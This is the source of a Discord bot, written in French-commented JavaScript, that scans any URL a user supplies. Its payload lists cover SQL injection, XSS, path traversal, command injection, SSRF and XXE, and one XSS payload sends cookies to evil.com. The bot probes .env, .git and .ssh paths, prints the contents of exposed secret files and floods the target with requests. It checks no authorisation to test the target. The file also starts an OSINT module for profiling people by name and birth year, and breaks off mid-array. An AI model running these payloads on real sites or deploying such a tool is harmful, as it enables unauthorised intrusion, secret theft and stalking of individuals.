require('dotenv').config();
const {
  Client,
  GatewayIntentBits,
  EmbedBuilder,
  ActionRowBuilder,
  ButtonBuilder,
  ButtonStyle,
  AttachmentBuilder,
  Events,
  ModalBuilder,
  TextInputBuilder,
  TextInputStyle,
  MessageFlags
} = require('discord.js');

const TOKEN = process.env.TOKEN;
const LOG_CHANNEL = process.env.LOG_CHANNEL;

const client = new Client({
  intents: [
    GatewayIntentBits.Guilds,
    GatewayIntentBits.GuildMessages,
    GatewayIntentBits.MessageContent
  ]
});

const logo = new AttachmentBuilder('./logo.png');

// ===================== VALIDATION URL
function isValidIpPort(input) {
  // Vérifie que c'est bien format IP:PORT ou IP
  const ipPortRegex = /^(\d{1,3}\.){3}\d{1,3}(:\d{1,5})?$/;
  if (!ipPortRegex.test(input)) return false;

  // Vérifie que les octets IP sont valides
  const parts = input.split(':');
  const ipParts = parts[0].split('.').map(Number);
  if (ipParts.some(n => n < 0 || n > 255)) return false;

  // Vérifie le port si présent
  if (parts[1]) {
    const port = parseInt(parts[1]);
    if (port < 1 || port > 65535) return false;
  }

  return true;
}

// ===================== BANQUE DE TESTS DE SÉCURITÉ
const scanModules = {
  // ========== TESTS HEADERS HTTP ==========
  httpHeaders: async (url) => {
    const results = [];
    try {
      const controller = new AbortController();
      const timeout = setTimeout(() => controller.abort(), 10000);
      const res = await fetch(url, { signal: controller.signal, redirect: 'follow', follow: 5 });
      clearTimeout(timeout);

      const headers = res.headers;
      const checks = [
        { name: "Strict-Transport-Security", severity: "High", desc: "HSTS manquant — risque de downgrade attack" },
        { name: "X-Content-Type-Options", severity: "Medium", desc: "Protection MIME sniffing manquante" },
        { name: "X-Frame-Options", severity: "Medium", desc: "Clickjacking possible — header X-Frame-Options absent" },
        { name: "Content-Security-Policy", severity: "High", desc: "CSP manquant — risque XSS élevé" },
        { name: "X-XSS-Protection", severity: "Low", desc: "Protection XSS navigateur désactivée" },
        { name: "Referrer-Policy", severity: "Low", desc: "Politique de referrer manquante" },
        { name: "Permissions-Policy", severity: "Low", desc: "Permissions-Policy manquante" },
        { name: "Access-Control-Allow-Origin", severity: "Critical", desc: "CORS peut-être trop permissif" }
      ];

      for (const check of checks) {
        if (!headers.get(check.name)) {
          results.push({ type: "Header manquant", name: check.name, severity: check.severity, detail: check.desc });
        }
      }

      // Vérifier le serveur
      const server = headers.get('Server');
      if (server) {
        results.push({ type: "Information", name: "Server", severity: "Info", detail: `Serveur: ${server}` });
      }

      // Vérifier les cookies
      const setCookie = headers.get('Set-Cookie') || headers.get('set-cookie');
      if (setCookie) {
        if (!setCookie.includes('Secure')) results.push({ type: "Cookie vulnérable", name: "Secure flag", severity: "High", detail: "Cookie sans flag Secure" });
        if (!setCookie.includes('HttpOnly')) results.push({ type: "Cookie vulnérable", name: "HttpOnly flag", severity: "Medium", detail: "Cookie sans flag HttpOnly" });
        if (!setCookie.includes('SameSite')) results.push({ type: "Cookie vulnérable", name: "SameSite flag", severity: "Medium", detail: "Cookie sans SameSite" });
      }

      return results;
    } catch (e) {
      return [{ type: "Erreur", name: "HTTP Headers", severity: "Info", detail: `Impossible de récupérer les headers: ${e.message}` }];
    }
  },

  // ========== SQL INJECTION TESTS ==========
  sqlInjection: async (url) => {
    const results = [];
    const payloads = [
      "' OR '1'='1",
      "' OR 1=1--",
      "' UNION SELECT NULL--",
      "'; DROP TABLE users--",
      "' OR '1'='1' /*",
      "1' AND 1=1--",
      "1' AND 1=2--",
      "' OR SLEEP(5)--",
      "'; WAITFOR DELAY '0:0:5'--",
      "' UNION SELECT @@version--",
      "admin' --",
      "admin' #",
      "1' ORDER BY 1--",
      "' UNION SELECT 1,2,3,4,5--",
      "' OR 'x'='x",
      "\" OR \"1\"=\"1",
      "1 OR 1=1",
      "' OR 1=1 #",
      "admin' OR '1'='1",
      "' OR 1=1/*"
    ];

    try {
      for (const payload of payloads.slice(0, 10)) {
        const testUrl = url + (url.includes('?') ? '&' : '?') + `test=${encodeURIComponent(payload)}`;
        const controller = new AbortController();
        const timeout = setTimeout(() => controller.abort(), 5000);
        const res = await fetch(testUrl, { signal: controller.signal });
        clearTimeout(timeout);
        const text = await res.text();

        const indicators = [
          'sql', 'mysql', 'syntax error', 'unclosed', 'quotation mark',
          'you have an error', 'warning: mysql', 'odbc', 'driver',
          'exception', 'microsoft ole db', 'violation of primary key',
          'duplicate entry', 'cannot insert', 'db2', 'sqlite',
          'postgresql', 'oracle', 'driver', 'ora-', 'microsoft'
        ];

        if (indicators.some(ind => text.toLowerCase().includes(ind))) {
          results.push({
            type: "SQL Injection",
            name: "Faille SQL détectée",
            severity: "Critical",
            detail: `Payload "${payload}" a provoqué une erreur SQL — injection possible`
          });
          break;
        }
      }

      // Test blind SQL avec timing
      for (const payload of ["' OR SLEEP(2)--", "1' AND SLEEP(2)--"]) {
        const start = Date.now();
        const testUrl = url + (url.includes('?') ? '&' : '?') + `test=${encodeURIComponent(payload)}`;
        try {
          const controller = new AbortController();
          const timeout = setTimeout(() => controller.abort(), 10000);
          await fetch(testUrl, { signal: controller.signal });
          clearTimeout(timeout);
          const elapsed = Date.now() - start;
          if (elapsed > 2000) {
            results.push({
              type: "SQL Injection (Blind)",
              name: "Blind SQL Injection basée sur le temps",
              severity: "Critical",
              detail: `Temps de réponse: ${elapsed}ms — injection SQL aveugle possible`
            });
            break;
          }
        } catch (e) { }
      }

      if (results.length === 0) {
        results.push({ type: "SQL Injection", name: "Test terminé", severity: "Info", detail: "Aucune injection SQL évidente détectée" });
      }
    } catch (e) {
      results.push({ type: "Erreur", name: "SQL Injection", severity: "Info", detail: `Erreur: ${e.message}` });
    }
    return results;
  },

  // ========== XSS TESTS ==========
  xss: async (url) => {
    const results = [];
    const payloads = [
      "<script>alert(1)</script>",
      "<img src=x onerror=alert(1)>",
      "<svg onload=alert(1)>",
      "javascript:alert(1)",
      "\"><script>alert(1)</script>",
      "'><script>alert(1)</script>",
      "'';!--\"<XSS>=&{()}",
      "<SCRIPT>alert('XSS')</SCRIPT>",
      "<img src=\"javascript:alert('XSS')\">",
      "<body onload=alert('XSS')>",
      "<input onfocus=alert('XSS') autofocus>",
      "<details open ontoggle=alert('XSS')>",
      "<iframe src=javascript:alert('XSS')>",
      "<math><mtext><table><mglyph><style><!--</style><img src=x onerror=alert(1)>",
      "{{constructor.constructor('alert(1)')()}}",
      "${alert(1)}",
      "[alert(1)]",
      "<script>fetch('https://evil.com/?c='+document.cookie)</script>"
    ];

    try {
      for (const payload of payloads.slice(0, 10)) {
        const testUrl = url + (url.includes('?') ? '&' : '?') + `q=${encodeURIComponent(payload)}`;
        const controller = new AbortController();
        const timeout = setTimeout(() => controller.abort(), 5000);
        const res = await fetch(testUrl, { signal: controller.signal });
        clearTimeout(timeout);
        const text = await res.text();

        if (text.includes(payload) && !text.includes(encodeURIComponent(payload))) {
          results.push({
            type: "XSS",
            name: "Cross-Site Scripting",
            severity: "Critical",
            detail: `XSS réfléchi détecté avec payload: ${payload.substring(0, 50)}`
          });
          break;
        }
      }

      // Test XSS stocké
      if (url.includes('?')) {
        const baseUrl = url.split('?')[0];
        const storedPayloads = ["<script>alert('stored')</script>", "<img src=x onerror=alert('stored')>"];
        for (const payload of storedPayloads) {
          try {
            await fetch(baseUrl, {
              method: 'POST',
              headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
              body: `comment=${encodeURIComponent(payload)}&submit=1`
            });
          } catch (e) { }
        }
      }

      if (results.length === 0) {
        results.push({ type: "XSS", name: "Test terminé", severity: "Info", detail: "Aucune XSS évidente détectée" });
      }
    } catch (e) {
      results.push({ type: "Erreur", name: "XSS", severity: "Info", detail: `Erreur: ${e.message}` });
    }
    return results;
  },

  // ========== DIRECTORY LISTING & FILES ==========
  directoryEnumeration: async (url) => {
    const results = [];
    const paths = [
      "/admin", "/backup", "/config", "/conf", "/wp-admin", "/wp-content",
      "/phpmyadmin", "/mysql", "/.git", "/.env", "/.htaccess",
      "/robots.txt", "/sitemap.xml", "/crossdomain.xml",
      "/admin/", "/administrator", "/manager", "/panel",
      "/login", "/signin", "/dashboard", "/api",
      "/uploads", "/files", "/download", "/images",
      "/.svn", "/.DS_Store", "/info.php", "/test.php",
      "/phpinfo.php", "/debug", "/swagger", "/api-docs",
      "/graphql", "/.well-known", "/server-status",
      "/cgi-bin/", "/server-info", "/status",
      "/console", "/actuator", "/health", "/metrics",
      "/wp-json", "/xmlrpc.php", "/backup.sql",
      "/database.sql", "/dump.sql", "/.aws", "/.ssh",
      "/npm-debug.log", "/composer.json", "/package.json",
      "/web.config", "/configuration.php", "/config.php",
      "/db.php", "/conn.php", "/secret"
    ];

    try {
      const baseUrl = url.match(/^https?:\/\/[^\/]+/)[0];
      let count = 0;

      for (const path of paths) {
        try {
          const controller = new AbortController();
          const timeout = setTimeout(() => controller.abort(), 3000);
          const res = await fetch(baseUrl + path, { signal: controller.signal, redirect: 'manual' });
          clearTimeout(timeout);

          if (res.status === 200 && !path.includes('.')) {
            const text = await res.text();
            // Directory listing detection
            if (text.includes('Index of') || text.includes('<title>Index of') || text.includes('Parent Directory')) {
              results.push({
                type: "Directory Listing",
                name: path,
                severity: "Critical",
                detail: `Directory listing activé sur ${path}`
              });
            } else if (text.length > 50) {
              results.push({
                type: "Page accessible",
                name: path,
                severity: "Medium",
                detail: `Page accessible sans authentification (HTTP ${res.status})`
              });
            }
            count++;
          } else if (res.status === 301 || res.status === 302) {
            const location = res.headers.get('location') || '';
            results.push({
              type: "Redirection",
              name: path,
              severity: "Low",
              detail: `Redirection vers ${location}`
            });
          } else if (res.status === 403) {
            results.push({
              type: "Accès restreint",
              name: path,
              severity: "Low",
              detail: `403 Forbidden — peut contenir des fichiers sensibles`
            });
          }
        } catch (e) { }
      }

      // Test spécifique pour fichiers sensibles
      const sensitiveFiles = ["/.env", "/.git/config", "/backup.sql", "/wp-config.php"];
      for (const file of sensitiveFiles) {
        try {
          const controller = new AbortController();
          const timeout = setTimeout(() => controller.abort(), 3000);
          const res = await fetch(baseUrl + file, { signal: controller.signal });
          clearTimeout(timeout);
          if (res.status === 200) {
            const text = await res.text();
            if (text.length > 10) {
              results.push({
                type: "Fichier sensible exposé",
                name: file,
                severity: "Critical",
                detail: `Fichier sensible accessible publiquement — ${text.substring(0, 100)}...`
              });
            }
          }
        } catch (e) { }
      }

      if (results.length === 0) {
        results.push({ type: "Directory Enumeration", name: "Scan terminé", severity: "Info", detail: "Aucun dossier/fichier sensible découvert" });
      }
    } catch (e) {
      results.push({ type: "Erreur", name: "Directory Enumeration", severity: "Info", detail: `Erreur: ${e.message}` });
    }
    return results;
  },

  // ========== SSL/TLS CHECK ==========
  sslTls: async (url) => {
    const results = [];
    try {
      if (url.startsWith('https://')) {
        const controller = new AbortController();
        const timeout = setTimeout(() => controller.abort(), 10000);
        const res = await fetch(url, { signal: controller.signal });
        clearTimeout(timeout);
        const socket = res.socket || {};
        const cert = socket.getPeerCertificate ? socket.getPeerCertificate() : {};

        // Vérification expiration certificat
        if (cert.valid_to) {
          const expiry = new Date(cert.valid_to);
          const now = new Date();
          const daysLeft = Math.floor((expiry - now) / (1000 * 60 * 60 * 24));

          if (daysLeft < 0) {
            results.push({ type: "SSL/TLS", name: "Certificat expiré", severity: "Critical", detail: `Le certificat a expiré depuis ${Math.abs(daysLeft)} jours` });
          } else if (daysLeft < 30) {
            results.push({ type: "SSL/TLS", name: "Certificat va expirer", severity: "High", detail: `Le certificat expire dans ${daysLeft} jours (${expiry.toISOString()})` });
          } else {
            results.push({ type: "SSL/TLS", name: "Validité certificat", severity: "Info", detail: `Certificat valide jusqu'au ${expiry.toISOString().split('T')[0]} (${daysLeft} jours restants)` });
          }

          if (cert.issuer) {
            results.push({ type: "SSL/TLS", name: "Émetteur", severity: "Info", detail: `CA: ${cert.issuer.O || cert.issuer.CN || 'Inconnu'}` });
          }
          if (cert.subject) {
            results.push({ type: "SSL/TLS", name: "Sujet", severity: "Info", detail: `CN: ${cert.subject.CN || 'Inconnu'}` });
          }
        }

        // Vérification TLS version (basique)
        const protocol = socket.getProtocol ? socket.getProtocol() : 'Inconnu';
        results.push({ type: "SSL/TLS", name: "Protocole", severity: "Info", detail: `Version TLS: ${protocol}` });

        if (protocol && protocol.includes('1.0') || protocol.includes('1.1')) {
          results.push({ type: "SSL/TLS", name: "Version obsolète", severity: "High", detail: `TLS ${protocol} est obsolète et vulnérable` });
        }
      } else {
        results.push({ type: "SSL/TLS", name: "Non HTTPS", severity: "High", detail: "Le site n'utilise pas HTTPS — toutes les communications sont en clair" });
      }
    } catch (e) {
      results.push({ type: "Erreur", name: "SSL/TLS", severity: "Info", detail: `Erreur SSL/TLS: ${e.message}` });
    }
    return results;
  },

  // ========== CORS CONFIGURATION ==========
  cors: async (url) => {
    const results = [];
    try {
      const controller = new AbortController();
      const timeout = setTimeout(() => controller.abort(), 5000);
      const res = await fetch(url, {
        signal: controller.signal,
        headers: { 'Origin': 'https://evil.com' }
      });
      clearTimeout(timeout);

      const acao = res.headers.get('Access-Control-Allow-Origin');
      const acac = res.headers.get('Access-Control-Allow-Credentials');

      if (acao === '*') {
        results.push({ type: "CORS", name: "ACAO: *", severity: "Critical", detail: "Access-Control-Allow-Origin: * — n'importe quel site peut lire les réponses" });
      } else if (acao === 'https://evil.com' || acao === 'null') {
        results.push({ type: "CORS", name: "ACAO reflété", severity: "High", detail: `Origin reflétée: ${acao} — contournement CORS possible` });
      } else if (acao) {
        results.push({ type: "CORS", name: "ACAO restreint", severity: "Low", detail: `Origin autorisée: ${acao}` });
      }

      if (acac === 'true' && acao) {
        results.push({ type: "CORS", name: "Credentials autorisés", severity: "Critical", detail: "Access-Control-Allow-Credentials: true avec ACAO défini — exfiltration de cookies possible" });
      }
    } catch (e) {
      results.push({ type: "Erreur", name: "CORS", severity: "Info", detail: `Erreur CORS: ${e.message}` });
    }
    return results;
  },

  // ========== FORM DETECTION & CSRF ==========
  formAnalysis: async (url) => {
    const results = [];
    try {
      const controller = new AbortController();
      const timeout = setTimeout(() => controller.abort(), 5000);
      const res = await fetch(url, { signal: controller.signal });
      clearTimeout(timeout);
      const html = await res.text();

      // Détection formulaires
      const formRegex = /<form[^>]*>/gi;
      const inputRegex = /<input[^>]*type=["']?(?:text|email|password|search|number|tel|url)["']?[^>]*>/gi;
      const passwordRegex = /<input[^>]*type=["']?password["']?[^>]*>/gi;

      const forms = html.match(formRegex) || [];
      const inputs = html.match(inputRegex) || [];
      const passwords = html.match(passwordRegex) || [];

      results.push({ type: "Form Analysis", name: "Formulaires", severity: "Info", detail: `${forms.length} formulaire(s) détecté(s)` });
      results.push({ type: "Form Analysis", name: "Inputs texte", severity: "Info", detail: `${inputs.length} champ(s) texte détecté(s)` });

      if (passwords.length > 0) {
        results.push({ type: "Form Analysis", name: "Champs mot de passe", severity: "Medium", detail: `${passwords.length} champ(s) mot de passe — vérifier le HTTPS et l'autocomplete` });

        // Vérifier CSRF token
        const csrfRegex = /csrf|_token|authenticity_token|nonce/i;
        if (!csrfRegex.test(html)) {
          results.push({ type: "CSRF", name: "Protection CSRF manquante", severity: "High", detail: "Aucun token CSRF détecté dans les formulaires" });
        }
      }

      // Vérifier autocomplete
      const autocompleteOn = html.match(/autocomplete\s*=\s*["']?on["']?/gi);
      if (autocompleteOn) {
        results.push({ type: "Form Analysis", name: "Autocomplete", severity: "Low", detail: `${autocompleteOn.length} champ(s) avec autocomplete=on` });
      }
    } catch (e) {
      results.push({ type: "Erreur", name: "Form Analysis", severity: "Info", detail: `Erreur: ${e.message}` });
    }
    return results;
  },

  // ========== PATH TRAVERSAL ==========
  pathTraversal: async (url) => {
    const results = [];
    const payloads = [
      "../../../../etc/passwd",
      "..\\..\\..\\..\\windows\\win.ini",
      "%2e%2e%2f%2e%2e%2fetc/passwd",
      "....//....//....//etc/passwd",
      "../../../../../etc/shadow",
      "../../../../../../../../../../etc/passwd",
      "..%252f..%252f..%252fetc/passwd",
      "/../../../etc/passwd",
      "..\\..\\..\\..\\..\\..\\etc\\passwd",
      "../../../../../../windows/win.ini"
    ];

    try {
      const baseUrl = url.match(/^https?:\/\/[^\/]+/)[0];

      for (const payload of payloads.slice(0, 8)) {
        const testUrl = `${baseUrl}/${payload}`;
        try {
          const controller = new AbortController();
          const timeout = setTimeout(() => controller.abort(), 4000);
          const res = await fetch(testUrl, { signal: controller.signal });
          clearTimeout(timeout);
          const text = await res.text();

          if (text.includes('root:x:0:0:') || text.includes('bin:x:1:') || text.includes('[fonts]') || text.includes('NTUSER.DAT')) {
            results.push({
              type: "Path Traversal",
              name: "Faille de path traversal",
              severity: "Critical",
              detail: `Path traversal détecté avec payload: ${payload}`
            });
            break;
          }
        } catch (e) { }
      }

      if (results.length === 0) {
        results.push({ type: "Path Traversal", name: "Test terminé", severity: "Info", detail: "Aucune path traversal évidente détectée" });
      }
    } catch (e) {
      results.push({ type: "Erreur", name: "Path Traversal", severity: "Info", detail: `Erreur: ${e.message}` });
    }
    return results;
  },

  // ========== COMMAND INJECTION ==========
  commandInjection: async (url) => {
    const results = [];
    const payloads = [
      "; ls",
      "| ls",
      "`ls`",
      "$(ls)",
      "; whoami",
      "| whoami",
      "; id",
      "| id",
      "&& ls",
      "|| ls",
      "; ping -c 1 127.0.0.1",
      "| cat /etc/passwd",
      "; cat /etc/passwd",
      "& dir",
      "| dir"
    ];

    try {
      for (const payload of payloads.slice(0, 10)) {
        const testUrl = url + (url.includes('?') ? '&' : '?') + `cmd=${encodeURIComponent(payload)}`;
        try {
          const controller = new AbortController();
          const timeout = setTimeout(() => controller.abort(), 5000);
          const res = await fetch(testUrl, { signal: controller.signal });
          clearTimeout(timeout);
          const text = await res.text();

          const indicators = [
            'root:', 'bin:', 'daemon:', 'uid=', 'gid=',
            'groups=', 'Linux ', 'GNU/', 'apps/',
            'Microsoft Windows', 'Directory of'
          ];

          if (indicators.some(ind => text.includes(ind))) {
            results.push({
              type: "Command Injection",
              name: "Injection de commandes",
              severity: "Critical",
              detail: `Injection de commande détectée avec payload: ${payload}`
            });
            break;
          }
        } catch (e) { }
      }

      if (results.length === 0) {
        results.push({ type: "Command Injection", name: "Test terminé", severity: "Info", detail: "Aucune injection de commande évidente détectée" });
      }
    } catch (e) {
      results.push({ type: "Erreur", name: "Command Injection", severity: "Info", detail: `Erreur: ${e.message}` });
    }
    return results;
  },

  // ========== OPEN REDIRECT ==========
  openRedirect: async (url) => {
    const results = [];
    const testUrls = [
      "?redirect=https://evil.com",
      "?url=https://evil.com",
      "?next=https://evil.com",
      "?return=https://evil.com",
      "?target=https://evil.com",
      "?to=https://evil.com"
    ];

    try {
      const baseUrl = url.match(/^https?:\/\/[^\/]+/)[0];

      for (const param of testUrls) {
        const testUrl = baseUrl + param;
        try {
          const controller = new AbortController();
          const timeout = setTimeout(() => controller.abort(), 5000);
          const res = await fetch(testUrl, { signal: controller.signal, redirect: 'manual' });
          clearTimeout(timeout);

          if (res.status === 301 || res.status === 302 || res.status === 307 || res.status === 308) {
            const location = res.headers.get('location') || '';
            if (location.includes('evil.com')) {
              results.push({
                type: "Open Redirect",
                name: "Redirection ouverte",
                severity: "High",
                detail: `Open redirect détecté via paramètre: ${param} → ${location}`
              });
              break;
            }
          }
        } catch (e) { }
      }

      if (results.length === 0) {
        results.push({ type: "Open Redirect", name: "Test terminé", severity: "Info", detail: "Aucun open redirect détecté" });
      }
    } catch (e) {
      results.push({ type: "Erreur", name: "Open Redirect", severity: "Info", detail: `Erreur: ${e.message}` });
    }
    return results;
  },

  // ========== SERVER-SIDE REQUEST FORGERY (SSRF) ==========
  ssrf: async (url) => {
    const results = [];
    const ssrfPayloads = [
      "?url=http://169.254.169.254/latest/meta-data/",
      "?url=http://127.0.0.1:80",
      "?url=http://localhost:3306",
      "?url=http://[::1]:80",
      "?url=file:///etc/passwd",
      "?url=http://0.0.0.0:8080",
      "?url=http://10.0.0.1",
      "?url=http://192.168.1.1"
    ];

    try {
      for (const payload of ssrfPayloads.slice(0, 5)) {
        const testUrl = (url.includes('?') ? url.split('?')[0] : url) + payload;
        try {
          const controller = new AbortController();
          const timeout = setTimeout(() => controller.abort(), 8000);
          const res = await fetch(testUrl, { signal: controller.signal });
          clearTimeout(timeout);
          const text = await res.text();

          if (text.includes('root:x:') || text.includes('meta-data') || text.includes('instance-id') || text.includes('ami-id')) {
            results.push({
              type: "SSRF",
              name: "Server-Side Request Forgery",
              severity: "Critical",
              detail: `SSRF détecté avec payload: ${payload}`
            });
            break;
          }
        } catch (e) { }
      }

      if (results.length === 0) {
        results.push({ type: "SSRF", name: "Test terminé", severity: "Info", detail: "Aucun SSRF évident détecté" });
      }
    } catch (e) {
      results.push({ type: "Erreur", name: "SSRF", severity: "Info", detail: `Erreur: ${e.message}` });
    }
    return results;
  },

  // ========== XXE (XML External Entity) ==========
  xxe: async (url) => {
    const results = [];
    const xxePayload = `<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<root>&xxe;</root>`;

    try {
      const controller = new AbortController();
      const timeout = setTimeout(() => controller.abort(), 5000);
      const res = await fetch(url, {
        signal: controller.signal,
        method: 'POST',
        headers: { 'Content-Type': 'application/xml' },
        body: xxePayload
      });
      clearTimeout(timeout);
      const text = await res.text();

      if (text.includes('root:x:0:0:') || text.includes('bin:x:')) {
        results.push({ type: "XXE", name: "XML External Entity", severity: "Critical", detail: "XXE détecté — lecture de fichier possible via entité XML" });
      } else {
        results.push({ type: "XXE", name: "Test terminé", severity: "Info", detail: "Aucun XXE évident détecté" });
      }
    } catch (e) {
      results.push({ type: "Erreur", name: "XXE", severity: "Info", detail: `Erreur: ${e.message}` });
    }
    return results;
  },

  // ========== CMS DETECTION ==========
  cmsDetection: async (url) => {
    const results = [];
    const cmsSignatures = [
      { name: "WordPress", indicators: ["/wp-content/", "/wp-admin/", "/wp-includes/", "wp-json"] },
      { name: "Joomla", indicators: ["/components/", "/modules/", "/templates/", "joomla"] },
      { name: "Drupal", indicators: ["/sites/default/", "/core/", "drupal"] },
      { name: "Magento", indicators: ["/skin/frontend/", "/media/", "Magento"] },
      { name: "Shopify", indicators: ["myshopify.com", "cdn.shopify.com"] },
      { name: "PrestaShop", indicators: ["/modules/", "/themes/", "prestashop"] },
      { name: "Laravel", indicators: ["laravel", "Laravel"] },
      { name: "Symfony", indicators: ["symfony", "_profiler"] }
    ];

    try {
      const controller = new AbortController();
      const timeout = setTimeout(() => controller.abort(), 5000);
      const res = await fetch(url, { signal: controller.signal });
      clearTimeout(timeout);
      const html = await res.text();
      const headers = res.headers;

      // Vérifier headers
      const poweredBy = headers.get('X-Powered-By') || '';
      const generator = (html.match(/<meta name="generator"[^>]*content=["']([^"']+)["']/i) || [])[1] || '';

      if (poweredBy) results.push({ type: "CMS Detection", name: "X-Powered-By", severity: "Info", detail: poweredBy });
      if (generator) results.push({ type: "CMS Detection", name: "Generator meta", severity: "Info", detail: generator });

      for (const cms of cmsSignatures) {
        const found = cms.indicators.filter(ind => html.includes(ind));
        if (found.length >= 2) {
          results.push({ type: "CMS Detection", name: cms.name, severity: "Info", detail: `${cms.name} détecté (signatures: ${found.join(', ')})` });
          break;
        }
      }

      if (results.length === 0) {
        results.push({ type: "CMS Detection", name: "Aucun CMS", severity: "Info", detail: "Aucun CMS majeur détecté" });
      }
    } catch (e) {
      results.push({ type: "Erreur", name: "CMS Detection", severity: "Info", detail: `Erreur: ${e.message}` });
    }
    return results;
  },

  // ========== JAVASCRIPT ANALYSIS ==========
  jsAnalysis: async (url) => {
    const results = [];
    try {
      const controller = new AbortController();
      const timeout = setTimeout(() => controller.abort(), 5000);
      const res = await fetch(url, { signal: controller.signal });
      clearTimeout(timeout);
      const html = await res.text();

      // Extraire les scripts
      const scriptRegex = /<script[^>]*src=["']([^"']+)["']/gi;
      const inlineRegex = /<script[^>]*>([\s\S]*?)<\/script>/gi;
      const scripts = [];
      let match;

      while ((match = scriptRegex.exec(html)) !== null) {
        scripts.push({ type: 'external', src: match[1] });
      }
      while ((match = inlineRegex.exec(html)) !== null) {
        if (match[1].trim().length > 10) {
          scripts.push({ type: 'external', src: `inline (${match[1].substring(0, 50)}...)` });
        }
      }

      results.push({ type: "JS Analysis", name: "Scripts détectés", severity: "Info", detail: `${scripts.length} script(s) trouvé(s)` });

      // Vérifier les scripts externes dangereux
      const dangerousPatterns = ['eval(', 'document.write(', 'innerHTML', 'outerHTML', 'setTimeout(', 'setInterval(', 'new Function('];
      for (const script of scripts) {
        if (script.type === 'external' && script.src) {
          try {
            const scriptUrl = script.src.startsWith('http') ? script.src : (url.match(/^https?:\/\/[^\/]+/)[0] + script.src);
            const contr = new AbortController();
            const t = setTimeout(() => contr.abort(), 3000);
            const scriptRes = await fetch(scriptUrl, { signal: contr.signal });
            clearTimeout(t);
            const code = await scriptRes.text();

            for (const pattern of dangerousPatterns) {
              if (code.includes(pattern)) {
                results.push({ type: "JS Analysis", name: "Pratique dangereuse", severity: "Medium", detail: `${script.src} contient ${pattern}` });
              }
            }
          } catch (e) { }
        }
      }
    } catch (e) {
      results.push({ type: "Erreur", name: "JS Analysis", severity: "Info", detail: `Erreur: ${e.message}` });
    }
    return results;
  },

  // ========== RATE LIMITING TEST ==========
  rateLimiting: async (url) => {
    const results = [];
    try {
      const start = Date.now();
      let successCount = 0;
      let blocked = false;

      for (let i = 0; i < 50; i++) {
        try {
          const controller = new AbortController();
          const timeout = setTimeout(() => controller.abort(), 2000);
          const res = await fetch(url, { signal: controller.signal });
          clearTimeout(timeout);

          if (res.status === 429) {
            blocked = true;
            results.push({ type: "Rate Limiting", name: "Rate limit actif", severity: "Info", detail: `Rate limiting détecté après ${successCount} requêtes (HTTP 429)` });
            break;
          }
          successCount++;
        } catch (e) {
          break;
        }
      }

      if (!blocked) {
        results.push({ type: "Rate Limiting", name: "Pas de rate limit", severity: "Medium", detail: `${successCount} requêtes consécutives sans blocage — brute-force possible` });
      }
    } catch (e) {
      results.push({ type: "Erreur", name: "Rate Limiting", severity: "Info", detail: `Erreur: ${e.message}` });
    }
    return results;
  },

  // ========== WAF DETECTION ==========
  wafDetection: async (url) => {
    const results = [];
    const wafSignatures = {
      'Cloudflare': ['cloudflare', '__cfduid', 'cf-ray'],
      'CloudFront': 'x-amz-cf-id',
      'Akamai': 'akamai',
      'Incapsula': 'incapsula',
      'Sucuri': 'sucuri',
      'ModSecurity': 'mod_security',
      'F5 BIG-IP': 'big-ip',
      'AWS WAF': 'aws-waf',
      'Barracuda': 'barracuda',
      'Wordfence': 'wordfence'
    };

    try {
      const controller = new AbortController();
      const timeout = setTimeout(() => controller.abort(), 5000);
      const res = await fetch(url, { signal: controller.signal });
      clearTimeout(timeout);
      const headers = res.headers;
      const headersStr = JSON.stringify([...headers]).toLowerCase();

      // Test avec payload malveillant pour voir si le WAF bloque
      const controller2 = new AbortController();
      const timeout2 = setTimeout(() => controller2.abort(), 5000);
      const res2 = await fetch(url + "?q=<script>alert(1)</script>", { signal: controller2.signal });
      clearTimeout(timeout2);
      const blockedStatus = res2.status === 403 || res2.status === 406 || res2.status === 429;

      let detected = false;
      for (const [name, sig] of Object.entries(wafSignatures)) {
        const sigs = Array.isArray(sig) ? sig : [sig];
        if (sigs.some(s => headersStr.includes(s.toLowerCase()))) {
          results.push({ type: "WAF Detection", name: name, severity: "Info", detail: `WAF ${name} détecté` });
          detected = true;
          break;
        }
      }

      if (!detected) {
        results.push({ type: "WAF Detection", name: "Aucun WAF", severity: "Info", detail: blockedStatus ? "WAF non identifié mais comportement détecté (blocage)" : "Aucun WAF détecté" });
      }
    } catch (e) {
      results.push({ type: "Erreur", name: "WAF Detection", severity: "Info", detail: `Erreur: ${e.message}` });
    }
    return results;
  },

  // ========== CLICKJACKING ==========
  clickjacking: async (url) => {
    const results = [];
    try {
      const controller = new AbortController();
      const timeout = setTimeout(() => controller.abort(), 5000);
      const res = await fetch(url, { signal: controller.signal });
      clearTimeout(timeout);

      const xfo = res.headers.get('X-Frame-Options');
      const csp = res.headers.get('Content-Security-Policy');

      if (!xfo && (!csp || !csp.includes('frame-ancestors'))) {
        results.push({ type: "Clickjacking", name: "Vulnérable au clickjacking", severity: "High", detail: "Le site peut être intégré dans une iframe — X-Frame-Options et CSP frame-ancestors manquants" });
      } else if (xfo) {
        results.push({ type: "Clickjacking", name: "Protégé", severity: "Info", detail: `X-Frame-Options: ${xfo}` });
      }
    } catch (e) {
      results.push({ type: "Erreur", name: "Clickjacking", severity: "Info", detail: `Erreur: ${e.message}` });
    }
    return results;
  }
};

// ===================== ESTIMATION DU TEMPS
function estimateTime() {
  const modules = Object.keys(scanModules).length;
  const secondsPerModule = 12;
  const totalSeconds = modules * secondsPerModule;
  const minutes = Math.floor(totalSeconds / 60);
  const seconds = totalSeconds % 60;
  return { minutes, seconds, total: `${minutes} min ${seconds} sec` };
}

// =====================================================================
// MODULE OSINT COMPLET — Recherche publique approfondie
// =====================================================================

// Configuration des APIs (optionnelles — le bot fonctionne sans)
const OSINT_CONFIG = {
  HUNTER_API_KEY: process.env.HUNTER_API_KEY || null,
  HIBP_API_KEY: process.env.HIBP_API_KEY || null,
  GITHUB_TOKEN: process.env.GITHUB_TOKEN || null
};

// ===================== UTILITAIRES OSINT =====================
const osintUtils = {
  sanitizeUsername: (str) => {
    return str.toLowerCase()
      .normalize('NFD').replace(/[\u0300-\u036f]/g, '')
      .replace(/[^a-z0-9._-]/g, '')
      .replace(/\s+/g, '.');
  },

  generateUsernameVariations: (prenom, nom, annee) => {
    const p = prenom.toLowerCase().normalize('NFD').replace(/[\u0300-\u036f]/g, '');
    const n = nom.toLowerCase().normalize('NFD').replace(/[\u0300-\u036f]/g, '');
    const vars = new Set();
    const combos = [
